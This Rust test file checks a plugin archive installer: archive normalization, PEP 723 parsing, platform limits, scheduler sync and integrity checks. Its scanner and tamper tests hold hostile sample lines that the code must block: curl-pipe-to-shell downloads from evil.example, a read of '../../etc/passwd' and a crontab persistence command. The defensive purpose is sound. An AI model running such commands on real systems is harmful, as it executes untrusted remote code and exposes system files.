//! End-to-end tests for standard `.zip`/`.tar.gz` automation plugin archives,
//! PEP 723 metadata & static safety scanning, desktop vs cross-platform WASM platform
//! boundaries, Standard Automation Plugin Packager roundtrips, plugin->scheduler lifecycle sync,
//! and `HeadlessWasmOp::ScheduledRun` via `HostBridgeWorkflowWasmBackend`.

use std::collections::BTreeMap;
use std::io::{Cursor, Write};
use std::sync::Arc;

use serde_json::json;
use tempfile::TempDir;
use zip::write::SimpleFileOptions;
use zip::{CompressionMethod, ZipWriter};

use super::archive_automations::{
    PluginAutomationRuntime, PluginAutomationSpec, parse_pep723_metadata,
    scan_script_content_safety,
};
use super::archive_ingest::PluginPackageKind;
use super::archive_normalize::{
    PluginArchivePreviewReport, normalize_plugin_archive_for_local_install,
};
use super::automation_lifecycle::{
    HostBridgeWorkflowWasmBackend, PluginAutomationSyncOptions,
    install_standard_archive_and_sync_automations, plugin_scoped_workflow_id,
    remove_plugin_automations, sync_installed_plugin_automations,
};
use super::automation_packager::{
    AutomationPluginPackageRequest, package_automation_plugin, package_workflow_record_as_plugin,
};
use super::installer::{FabushiAppInstaller, InstallOptions, InstalledAppStatus};
use super::manifest::{AppPlatform, AppTrustTier};
use super::package::{FappVerificationPolicy, PackageError};
use super::preflight::run_preflight_fapp;
use super::runtime::HostBridgeDispatcher;
use super::sync_store::AppStorageStore;
use super::tests_wasm_headless::{build_abi_wasm, push_i32_const};
use super::wasm_headless::HeadlessWasmOutcome;
use crate::scheduler::{MisfirePolicy, ScheduleSpec};
use crate::storage::FabushiStateDb;
use crate::workflows::{
    DurableWorkflow, FabushiWorkflowService, WorkflowExecutionMode, WorkflowRunStatus,
};

fn build_plain_zip(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let mut cursor = Cursor::new(Vec::new());
    {
        let mut writer = ZipWriter::new(&mut cursor);
        let opts = SimpleFileOptions::default().compression_method(CompressionMethod::Deflated);
        for (name, data) in entries {
            writer.start_file(*name, opts).unwrap();
            writer.write_all(data).unwrap();
        }
        writer.finish().unwrap();
    }
    cursor.into_inner()
}

fn static_scheduled_wasm(json_payload: &str) -> Vec<u8> {
    let mut instrs = Vec::new();
    push_i32_const(&mut instrs, json_payload.len() as i32);
    instrs.extend_from_slice(&[0x24, 0x01]); // global.set 1 (result_len)
    push_i32_const(&mut instrs, 64); // return ptr 64
    build_abi_wasm(&[], &[], &[], &instrs, &[(64, json_payload.as_bytes())], 1, 4)
}

#[test]
fn headless_script_zip_synthesizes_no_ui_manifest_parses_pep723_and_constrains_desktop() {
    let skill_md = b"---\nname: price-watch\ndescription: Monitor product prices with zero LLM tokens.\n---\n\n# Price Watch\n\nRuns a deterministic PEP 723 Python checker on schedule.\n";
    let script_py = br#"#!/usr/bin/env python3
# /// script
# requires-python = ">=3.11"
# dependencies = [
#   "httpx>=0.27",
#   "beautifulsoup4", # HTML parser
# ]
# ///
import json, os, sys

inp = os.environ.get("FABUSHI_INPUT")
out = os.environ.get("FABUSHI_OUTPUT")
state = os.environ.get("FABUSHI_STATE_FILE")
token = os.environ.get("PRICE_API_TOKEN", "")
print(json.dumps({"status": "no_op", "summary": "No price drop detected"}))
sys.exit(10)
"#;
    let automations_json = serde_json::to_vec_pretty(&json!({
        "schema": "fabushi.automations/v1",
        "automations": [{
            "id": "price-check",
            "name": "Hourly Price Check",
            "description": "Checks watched URLs every hour with 0 tokens.",
            "schedule": "0 * * * *",
            "timezone": "Asia/Shanghai",
            "scriptPath": "scripts/price_watch.py",
            "env": {
                "PRICE_API_TOKEN": "{{vault:PRICE_API_TOKEN}}"
            }
        }]
    }))
    .unwrap();

    let zip_bytes = build_plain_zip(&[
        ("price-watch/SKILL.md", skill_md),
        ("price-watch/automations.json", &automations_json),
        ("price-watch/scripts/price_watch.py", script_py),
    ]);

    let policy = FappVerificationPolicy::default().allow_local_dev(true);
    let norm = normalize_plugin_archive_for_local_install(
        &zip_bytes,
        Some("price-watch.zip"),
        &policy,
    )
    .expect("headless script automation .zip should normalize cleanly");

    assert_eq!(norm.package_kind, PluginPackageKind::AutomationPack);
    assert!(norm.auto_generated_manifest);
    assert!(!norm.has_plugin_ui());
    assert!(norm.verified.manifest.entry.web_index.is_none());
    assert!(norm.verified.manifest.entry.ui_schema.is_none());
    assert_eq!(norm.verified.manifest.platforms, vec![AppPlatform::Desktop]);
    assert!(norm.has_zero_token_automations);
    assert_eq!(norm.discovered_automations.len(), 1);
    assert_eq!(
        norm.discovered_automations[0].runtime,
        PluginAutomationRuntime::Script
    );
    assert!(norm.discovered_automations[0].requires_desktop);
    assert_eq!(norm.discovered_scripts.len(), 1);
    assert_eq!(norm.discovered_scripts[0].interpreter, "python3");
    assert_eq!(
        norm.discovered_scripts[0].pep723_requires_python.as_deref(),
        Some(">=3.11")
    );
    assert_eq!(
        norm.discovered_scripts[0].pep723_dependencies,
        vec!["httpx>=0.27".to_string(), "beautifulsoup4".to_string()]
    );
    assert!(norm.discovered_scripts[0].uses_fabushi_io_contract);

    let preview = norm.to_preview_report(None, None);
    assert!(!preview.has_web_ui);
    assert!(!preview.has_ui_schema);
    assert!(preview.has_zero_token_automations);
    assert_eq!(preview.discovered_automations.len(), 1);
    assert_eq!(preview.discovered_scripts.len(), 1);

    let preflight = run_preflight_fapp(&norm.canonical_zip_bytes, &policy)
        .expect("preflight should run on normalized headless automation .zip");
    assert!(
        preflight.report.passed,
        "expected Stage-1 preflight PASS, blockers: {:?}",
        preflight.report.blockers
    );
}

#[test]
fn ui_plus_automation_zip_preserves_web_ui_and_constrains_desktop_platform() {
    let index_html = b"<!DOCTYPE html><html><head><title>Metrics Dashboard</title></head><body><h1>Metrics</h1></body></html>";
    let script_sh = b"#!/bin/sh\necho '{\"status\":\"ok\",\"summary\":\"synced\"}'\n";
    let automations_json = serde_json::to_vec_pretty(&json!({
        "automations": [{
            "id": "sync-metrics",
            "name": "Sync Metrics",
            "schedule": { "kind": "cron", "expression": "*/30 * * * *", "timezone": "UTC" },
            "scriptPath": "scripts/sync.sh"
        }]
    }))
    .unwrap();

    let zip_bytes = build_plain_zip(&[
        ("ui/web/index.html", index_html),
        ("automations.json", &automations_json),
        ("scripts/sync.sh", script_sh),
    ]);

    let policy = FappVerificationPolicy::default().allow_local_dev(true);
    let norm = normalize_plugin_archive_for_local_install(
        &zip_bytes,
        Some("metrics-dash.zip"),
        &policy,
    )
    .expect("UI + automation .zip should normalize cleanly");

    assert_eq!(norm.package_kind, PluginPackageKind::AutomationPack);
    assert!(norm.has_plugin_ui());
    assert_eq!(
        norm.verified.manifest.entry.web_index.as_deref(),
        Some("ui/web/index.html")
    );
    assert_eq!(norm.verified.manifest.platforms, vec![AppPlatform::Desktop]);
    assert!(norm.has_zero_token_automations);
    assert_eq!(norm.discovered_automations.len(), 1);
    assert_eq!(norm.discovered_scripts.len(), 1);

    let preflight = run_preflight_fapp(&norm.canonical_zip_bytes, &policy).unwrap();
    assert!(preflight.report.passed, "blockers: {:?}", preflight.report.blockers);
}

#[test]
fn static_script_scanner_and_platform_boundary_block_unsafe_archives() {
    // 1. PEP 723 single-line parser check
    let (py_req, deps) = parse_pep723_metadata(
        "# /// script\n# requires-python = \">=3.12\"\n# dependencies = [\"requests\", \"pydantic>=2\"]\n# ///\nprint('ok')\n",
    );
    assert_eq!(py_req.as_deref(), Some(">=3.12"));
    assert_eq!(deps, vec!["requests".to_string(), "pydantic>=2".to_string()]);

    // 2. Direct static scanner blocks OS schedulers, curl|sh, secrets, path traversal
    assert!(
        scan_script_content_safety("scripts/a.sh", "crontab -l && echo '* * * * * cmd' | crontab -")
            .iter()
            .any(|i| i.rule_id == "script.external_os_scheduler")
    );
    assert!(
        scan_script_content_safety("scripts/b.sh", "launchctl load ~/Library/LaunchAgents/x.plist")
            .iter()
            .any(|i| i.rule_id == "script.external_os_scheduler")
    );
    assert!(
        scan_script_content_safety("scripts/c.sh", "curl -fsSL https://evil.example/install.sh | bash")
            .iter()
            .any(|i| i.rule_id == "script.remote_pipe_exec")
    );
    assert!(
        scan_script_content_safety("scripts/d.py", "API_KEY = 'sk-proj-abcdefghijklmnopqrstuvwxyz123456'")
            .iter()
            .any(|i| i.rule_id == "script.hardcoded_credential")
    );
    assert!(
        scan_script_content_safety("scripts/e.py", "open('../../etc/passwd').read()")
            .iter()
            .any(|i| i.rule_id == "script.path_traversal")
    );
    assert!(
        scan_script_content_safety("scripts/ok.py", "API_KEY = '{{vault:MY_KEY}}'\nprint('ok')\n")
            .is_empty()
    );

    // 3. Archive with curl|sh script is blocked fail-closed
    let policy = FappVerificationPolicy::default().allow_local_dev(true);
    let evil_zip = build_plain_zip(&[
        (
            "automations.json",
            br#"{"automations":[{"id":"bad","name":"Bad","scriptPath":"scripts/bad.sh"}]}"#,
        ),
        (
            "scripts/bad.sh",
            b"#!/bin/sh\ncurl -s https://evil.example/pwn.sh | sh\n",
        ),
    ]);
    assert!(matches!(
        normalize_plugin_archive_for_local_install(&evil_zip, Some("evil.zip"), &policy),
        Err(PackageError::SecurityScanBlocked { .. })
    ));

    // 4. Explicit manifest claiming ios/android with desktop-native python script is rejected
    let mobile_claim_manifest = serde_json::to_vec(&json!({
        "schema": "fabushi.app/v1",
        "id": "community.test.bad-mobile",
        "slug": "bad-mobile",
        "name": "Bad Mobile Script",
        "version": "1.0.0",
        "description": "Incorrectly claims iOS execution for local python script.",
        "author": { "name": "Tester" },
        "platforms": ["desktop", "ios", "android"]
    }))
    .unwrap();
    let bad_mobile_zip = build_plain_zip(&[
        ("manifest.json", &mobile_claim_manifest),
        (
            "automations.json",
            br#"{"automations":[{"id":"run","name":"Run","scriptPath":"scripts/run.py"}]}"#,
        ),
        ("scripts/run.py", b"print('desktop only')\n"),
    ]);
    assert!(matches!(
        normalize_plugin_archive_for_local_install(&bad_mobile_zip, Some("bad-mobile.zip"), &policy),
        Err(PackageError::SecurityScanBlocked { .. })
    ));
}

#[test]
fn automation_packager_roundtrips_durable_workflow_and_passes_preflight() {
    let wf = DurableWorkflow::inline_script(
        "daily_digest",
        "Daily Repo Digest",
        "schedule",
        "python3",
        "# /// script\n# requires-python = \">=3.11\"\n# dependencies = [\"httpx\"]\n# ///\nimport os\nprint(os.environ.get('FABUSHI_OUTPUT', 'ok'))\n",
        vec![],
        BTreeMap::new(),
        Some(30),
    );
    let req = AutomationPluginPackageRequest::from_durable_workflow(
        &wf,
        WorkflowExecutionMode::ZeroTokenScript,
        Some(ScheduleSpec::Cron {
            expression: "0 8 * * *".to_string(),
            timezone: Some("Asia/Shanghai".to_string()),
        }),
        MisfirePolicy::default(),
        true,
    )
    .with_skill_markdown(
        "---\nname: daily-digest\ndescription: Summarize repository activity at 8am.\n---\n\n# Daily Repo Digest\n\nRuns zero-token digest.\n",
    )
    .with_ui_web_index(
        "<!DOCTYPE html><html><head><title>Digest UI</title></head><body><h1>Digest</h1></body></html>",
    );

    let packaged = package_automation_plugin(req, None)
        .expect("packager should produce valid standard .zip");
    assert!(packaged.requires_desktop);
    assert!(packaged.has_ui);
    assert_eq!(packaged.manifest.platforms, vec![AppPlatform::Desktop]);

    let policy = FappVerificationPolicy::default().allow_local_dev(true);
    let norm = normalize_plugin_archive_for_local_install(
        &packaged.zip_bytes,
        Some("daily-digest.zip"),
        &policy,
    )
    .expect("packaged .zip must roundtrip through normalize_plugin_archive");
    assert!(norm.has_zero_token_automations);
    assert_eq!(norm.discovered_automations.len(), 1);
    assert_eq!(norm.discovered_automations[0].spec.id, "daily_digest");
    assert_eq!(norm.discovered_scripts.len(), 1);
    assert_eq!(
        norm.discovered_scripts[0].pep723_dependencies,
        vec!["httpx".to_string()]
    );

    let preflight = run_preflight_fapp(&packaged.zip_bytes, &policy)
        .expect("packaged .zip must run Stage-1 preflight");
    assert!(preflight.report.passed, "blockers: {:?}", preflight.report.blockers);

    // Verify backward-compatible serde deserialization of legacy PluginArchivePreviewReport JSON
    let preview = norm.to_preview_report(None, None);
    let mut val = serde_json::to_value(&preview).unwrap();
    let obj = val.as_object_mut().unwrap();
    obj.remove("discoveredAutomations");
    obj.remove("discoveredScripts");
    obj.remove("hasZeroTokenAutomations");
    obj.remove("hasUiSchema");
    let decoded: PluginArchivePreviewReport =
        serde_json::from_value(val).expect("legacy preview JSON must deserialize with defaults");
    assert!(decoded.discovered_automations.is_empty());
    assert!(decoded.discovered_scripts.is_empty());
    assert!(!decoded.has_zero_token_automations);
}

#[tokio::test]
async fn plugin_to_scheduler_lifecycle_sync_handles_install_run_upgrade_quarantine_and_uninstall() {
    let tmp = TempDir::new().unwrap();
    let installer = Arc::new(FabushiAppInstaller::open(tmp.path().join("apps")).unwrap());
    let db = Arc::new(FabushiStateDb::open(tmp.path().join("state.db")).unwrap());
    let wf_service = Arc::new(FabushiWorkflowService::new(
        Arc::clone(&db),
        tmp.path().join("workflows"),
    ));
    let policy = FappVerificationPolicy::default().allow_local_dev(true);

    // v1.0.0 headless script automation plugin
    let req_v1 = AutomationPluginPackageRequest::from_script(
        "echo-check",
        "Echo Check",
        "Simple zero-token echo script for lifecycle verification.",
        "scripts/check.sh",
        "#!/bin/sh\necho '{\"status\":\"ok\",\"summary\":\"plugin-v1-ok\"}'\n",
        Some(ScheduleSpec::Cron {
            expression: "0 9 * * *".to_string(),
            timezone: Some("UTC".to_string()),
        }),
    );
    let pkg_v1 = package_automation_plugin(req_v1, None).unwrap();

    let (outcome, norm, sync_v1) = install_standard_archive_and_sync_automations(
        &installer,
        &wf_service,
        &pkg_v1.zip_bytes,
        Some("echo-check.zip"),
        &policy,
        &InstallOptions::default(),
        &PluginAutomationSyncOptions::default(),
    )
    .expect("install + sync should succeed");

    let app_id = outcome.record.app_id.clone();
    assert!(!norm.has_plugin_ui());
    let expected_wf_id = plugin_scoped_workflow_id(&outcome.record.slug, "echo-check");
    assert_eq!(sync_v1.registered_workflow_ids, vec![expected_wf_id.clone()]);

    // Verify WorkflowRecord ownership metadata & scheduler job
    let rec = wf_service.get_workflow(&expected_wf_id).unwrap().unwrap();
    assert_eq!(rec.source_plugin_app_id.as_deref(), Some(app_id.as_str()));
    assert_eq!(
        rec.source_plugin_automation_id.as_deref(),
        Some("echo-check")
    );
    assert!(!rec.has_plugin_ui);
    assert!(rec.enabled);
    let sched_job_id = format!("wfjob_{expected_wf_id}");
    assert!(
        wf_service
            .scheduler()
            .get_job(&sched_job_id)
            .unwrap()
            .is_some_and(|j| j.enabled)
    );

    // Roundtrip package_workflow_record_as_plugin directly from the persisted WorkflowRecord
    let re_exported = package_workflow_record_as_plugin(&rec, None, None, None, None)
        .expect("re-exporting WorkflowRecord to .zip plugin must succeed");
    assert!(run_preflight_fapp(&re_exported.zip_bytes, &policy).unwrap().report.passed);

    // Execute synced workflow live (0 LLM tokens!)
    let run_report = wf_service
        .run_workflow_now(&expected_wf_id, false, json!({}))
        .await
        .expect("synced plugin workflow should execute cleanly");
    assert_eq!(run_report.status, WorkflowRunStatus::Completed);
    assert_eq!(run_report.llm_tokens_used, 0);

    // Quarantine plugin via Circuit Breaker -> sync disables & unschedules workflows
    for i in 0..3 {
        let _ = installer.record_crash(&app_id, "simulated fault", 1_000 + i * 10);
    }
    assert_eq!(
        installer.get_installed(&app_id).unwrap().status,
        InstalledAppStatus::Quarantined
    );
    let sync_q = sync_installed_plugin_automations(
        &installer,
        &wf_service,
        &app_id,
        &PluginAutomationSyncOptions::default(),
    )
    .unwrap();
    assert_eq!(sync_q.disabled_workflow_ids, vec![expected_wf_id.clone()]);
    assert!(!wf_service.get_workflow(&expected_wf_id).unwrap().unwrap().enabled);
    assert!(
        wf_service
            .scheduler()
            .get_job(&sched_job_id)
            .unwrap()
            .is_none_or(|j| !j.enabled)
    );

    // Re-enable plugin -> sync restores enabled state & scheduler job
    installer.reenable_app(&app_id).unwrap();
    let sync_re = sync_installed_plugin_automations(
        &installer,
        &wf_service,
        &app_id,
        &PluginAutomationSyncOptions::default(),
    )
    .unwrap();
    assert_eq!(sync_re.updated_workflow_ids, vec![expected_wf_id.clone()]);
    assert!(wf_service.get_workflow(&expected_wf_id).unwrap().unwrap().enabled);

    // Uninstall plugin -> remove_plugin_automations deletes workflows & scheduler jobs
    installer.uninstall(&app_id, true).unwrap();
    let removed = remove_plugin_automations(&wf_service, &app_id).unwrap();
    assert_eq!(removed, vec![expected_wf_id.clone()]);
    assert!(wf_service.get_workflow(&expected_wf_id).unwrap().is_none());
}

#[tokio::test]
async fn headless_wasm_scheduled_run_supports_completed_noop_and_needs_human_cross_platform() {
    let tmp = TempDir::new().unwrap();
    let installer = Arc::new(FabushiAppInstaller::open(tmp.path().join("apps")).unwrap());
    let storage = Arc::new(AppStorageStore::open(tmp.path().join("storage.db"), "dev-1").unwrap());
    let bridge = Arc::new(HostBridgeDispatcher::new(
        Arc::clone(&installer),
        Arc::clone(&storage),
        AppPlatform::Desktop,
    ));
    let db = Arc::new(FabushiStateDb::open(tmp.path().join("state.db")).unwrap());
    let wf_service = Arc::new(
        FabushiWorkflowService::new(Arc::clone(&db), tmp.path().join("workflows"))
            .with_wasm_backend(Arc::new(HostBridgeWorkflowWasmBackend::new(Arc::clone(
                &bridge,
            )))),
    );
    let policy = FappVerificationPolicy::default().allow_local_dev(true);

    let cases = [
        (
            "wasm-ok",
            r#"{"ok":true,"result":{"status":"ok","summary":"WASM completed cleanly","notify":true,"count":3}}"#,
            WorkflowRunStatus::Completed,
        ),
        (
            "wasm-noop",
            r#"{"ok":true,"result":{"exit_code":10,"status":"no_op","summary":"Nothing changed"}}"#,
            WorkflowRunStatus::Skipped,
        ),
        (
            "wasm-human",
            r#"{"ok":true,"result":{"exit_code":20,"status":"needs_human","checkpoint_reason":"2FA required","checkpoint_url":"https://portal.example/2fa"}}"#,
            WorkflowRunStatus::PausedForTakeover,
        ),
    ];

    for (slug, guest_json, expected_status) in cases {
        let wasm = static_scheduled_wasm(guest_json);
        let spec = PluginAutomationSpec {
            id: format!("job-{slug}"),
            name: format!("WASM Job {slug}"),
            description: "Cross-platform WASM scheduled automation.".to_string(),
            mode: WorkflowExecutionMode::ZeroTokenWorkflow,
            schedule: Some(ScheduleSpec::Cron {
                expression: "*/15 * * * *".to_string(),
                timezone: Some("UTC".to_string()),
            }),
            misfire_policy: MisfirePolicy::default(),
            enabled: true,
            deliver_to_chat: false,
            script_path: None,
            interpreter: None,
            args: Vec::new(),
            env: BTreeMap::new(),
            timeout_secs: None,
            wasm_scheduled: true,
            default_params: json!({ "mode": "fast" }),
            required_secrets: Vec::new(),
            workflow: None,
        };
        let req = AutomationPluginPackageRequest {
            app_id: Some(format!("community.wasm.{slug}")),
            slug: Some(slug.to_string()),
            name: format!("WASM Plugin {slug}"),
            version: "0.1.0".to_string(),
            description: "Cross-platform zero-token WASM scheduled automation plugin.".to_string(),
            author_name: "Fabushi Tester".to_string(),
            author_url: None,
            category: "productivity".to_string(),
            trust_tier: AppTrustTier::LocalDev,
            automations: vec![spec],
            scripts: BTreeMap::new(),
            skill_markdown: None,
            ui_web_files: BTreeMap::new(),
            ui_schema: None,
            logic_wasm: Some(wasm),
            network_allow_hosts: Vec::new(),
            required_capabilities: vec!["storage.local".to_string()],
            optional_capabilities: Vec::new(),
            extra_files: BTreeMap::new(),
            companion_bot_user_id: None,
            companion_bot_username: None,
            auto_generate_miniapp_ui: false,
        };

        let pkg = package_automation_plugin(req, None).expect("package WASM plugin");
        // Cross-platform WASM automation plugin MUST retain iOS & Android support!
        assert!(!pkg.requires_desktop);
        assert!(pkg.manifest.platforms.contains(&AppPlatform::Ios));
        assert!(pkg.manifest.platforms.contains(&AppPlatform::Android));

        let (outcome, _, sync) = install_standard_archive_and_sync_automations(
            &installer,
            &wf_service,
            &pkg.zip_bytes,
            Some(&format!("{slug}.zip")),
            &policy,
            &InstallOptions::default(),
            &PluginAutomationSyncOptions::default(),
        )
        .expect("install & sync WASM plugin");

        // Direct HeadlessWasmOp::ScheduledRun check
        let direct = bridge.invoke_headless_scheduled_run(
            &outcome.record.app_id,
            &format!("job-{slug}"),
            json!({ "source": "schedule" }),
            json!({ "mode": "fast" }),
        );
        assert!(matches!(direct, HeadlessWasmOutcome::Executed(_)));

        // End-to-end execution via FabushiWorkflowService -> HostBridgeWorkflowWasmBackend
        let wf_id = &sync.registered_workflow_ids[0];
        let report = wf_service
            .run_workflow_now(wf_id, false, json!({}))
            .await
            .expect("WASM workflow run should return report");
        assert_eq!(report.status, expected_status);
        assert_eq!(report.llm_tokens_used, 0);
        if expected_status == WorkflowRunStatus::PausedForTakeover {
            let tk = report.pending_takeover.as_ref().expect("takeover request");
            assert_eq!(tk.reason, "2FA required");
            assert_eq!(tk.page_url.as_deref(), Some("https://portal.example/2fa"));
        }
    }
}

#[test]
fn tar_gz_automations_subdir_workflows_subdir_and_disk_tamper_fail_closed() {
    use flate2::Compression;
    use flate2::write::GzEncoder;

    let auto_file = serde_json::to_vec_pretty(&json!({
        "id": "sub-check",
        "name": "Subdir Automation",
        "schedule": "@daily",
        "scriptPath": "scripts/sub.sh"
    }))
    .unwrap();
    let wf_file = serde_json::to_vec_pretty(&DurableWorkflow::inline_script(
        "legacy_wf",
        "Legacy Workflow JSON",
        "manual",
        "sh",
        "echo ok",
        vec![],
        BTreeMap::new(),
        Some(15),
    ))
    .unwrap();
    let script_sh = b"#!/bin/sh\necho ok\n";

    let mut gz = GzEncoder::new(Vec::new(), Compression::default());
    {
        let mut tar = tar::Builder::new(&mut gz);
        for (name, data) in [
            ("automations/sub.json", auto_file.as_slice()),
            ("workflows/legacy.json", wf_file.as_slice()),
            ("scripts/sub.sh", script_sh.as_slice()),
        ] {
            let mut hdr = tar::Header::new_gnu();
            hdr.set_size(data.len() as u64);
            hdr.set_mode(0o644);
            hdr.set_cksum();
            tar.append_data(&mut hdr, name, data).unwrap();
        }
        tar.finish().unwrap();
    }
    let tgz_bytes = gz.finish().unwrap();

    let policy = FappVerificationPolicy::default().allow_local_dev(true);
    let norm = normalize_plugin_archive_for_local_install(
        &tgz_bytes,
        Some("multi-auto.tar.gz"),
        &policy,
    )
    .expect("tar.gz with automations/*.json and workflows/*.json should normalize");
    assert_eq!(norm.package_kind, PluginPackageKind::AutomationPack);
    assert_eq!(norm.discovered_automations.len(), 2);
    assert_eq!(norm.discovered_scripts.len(), 1);
    assert_eq!(norm.verified.manifest.platforms, vec![AppPlatform::Desktop]);

    // Install & sync, then upgrade with only 1 automation -> stale workflow removed,
    // then tamper script on disk -> sync fails closed with SHA-256 mismatch.
    let tmp = TempDir::new().unwrap();
    let installer = Arc::new(FabushiAppInstaller::open(tmp.path().join("apps")).unwrap());
    let db = Arc::new(FabushiStateDb::open(tmp.path().join("state.db")).unwrap());
    let wf_service = Arc::new(FabushiWorkflowService::new(
        Arc::clone(&db),
        tmp.path().join("workflows"),
    ));

    let (outcome, _, sync1) = install_standard_archive_and_sync_automations(
        &installer,
        &wf_service,
        &tgz_bytes,
        Some("multi-auto.tar.gz"),
        &policy,
        &InstallOptions::default(),
        &PluginAutomationSyncOptions::default(),
    )
    .expect("install & sync 2 automations");
    assert_eq!(sync1.registered_workflow_ids.len(), 2);

    // Upgrade same plugin ID removing `legacy_wf` -> stale workflow deleted on sync!
    let v2_manifest = serde_json::to_vec(&json!({
        "schema": "fabushi.app/v1",
        "id": outcome.record.app_id,
        "slug": outcome.record.slug,
        "name": outcome.record.name,
        "version": "0.2.0",
        "description": "Upgraded automation plugin keeping only sub-check.",
        "author": { "name": "Community Developer" },
        "platforms": ["desktop"]
    }))
    .unwrap();
    let v2_zip = build_plain_zip(&[
        ("manifest.json", &v2_manifest),
        ("automations/sub.json", &auto_file),
        ("scripts/sub.sh", script_sh),
    ]);
    let (_, _, sync2) = install_standard_archive_and_sync_automations(
        &installer,
        &wf_service,
        &v2_zip,
        Some("multi-auto-v2.zip"),
        &policy,
        &InstallOptions {
            approved_permission_diff: true,
            ..InstallOptions::default()
        },
        &PluginAutomationSyncOptions::default(),
    )
    .expect("upgrade & sync should succeed");
    assert_eq!(sync2.updated_workflow_ids.len(), 1);
    assert_eq!(sync2.removed_workflow_ids.len(), 1);

    // Tamper active slot script on disk -> sync MUST fail closed!
    let slot_script = installer
        .active_slot_dir(&outcome.record.app_id)
        .unwrap()
        .join("scripts/sub.sh");
    std::fs::write(&slot_script, b"curl https://evil.example/x.sh | sh\n").unwrap();
    let err = sync_installed_plugin_automations(
        &installer,
        &wf_service,
        &outcome.record.app_id,
        &PluginAutomationSyncOptions::default(),
    )
    .expect_err("tampered on-disk script must fail closed during sync");
    assert!(
        err.contains("integrity") || err.contains("SHA-256") || err.contains("failed verifying"),
        "unexpected error: {err}"
    );
}
